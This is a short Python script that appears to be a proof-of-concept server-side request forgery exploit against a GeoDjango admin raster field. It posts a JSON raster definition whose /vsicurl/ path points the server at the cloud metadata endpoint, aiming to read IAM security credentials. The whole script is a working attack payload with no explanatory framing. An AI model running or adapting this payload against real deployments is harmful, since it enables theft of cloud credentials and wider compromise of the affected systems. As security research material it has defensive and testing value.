#!/usr/bin/env python3
import json
import requests

ssrf_raster = {
    "driver": "VRT",
    "name": "/vsicurl/http://169.254.169.254/latest/meta-data/iam/security-credentials/",
}

requests.post(
    "http://127.0.0.1:8000/admin/geo/map/add/",
    data={"rast": json.dumps(ssrf_raster)},
)
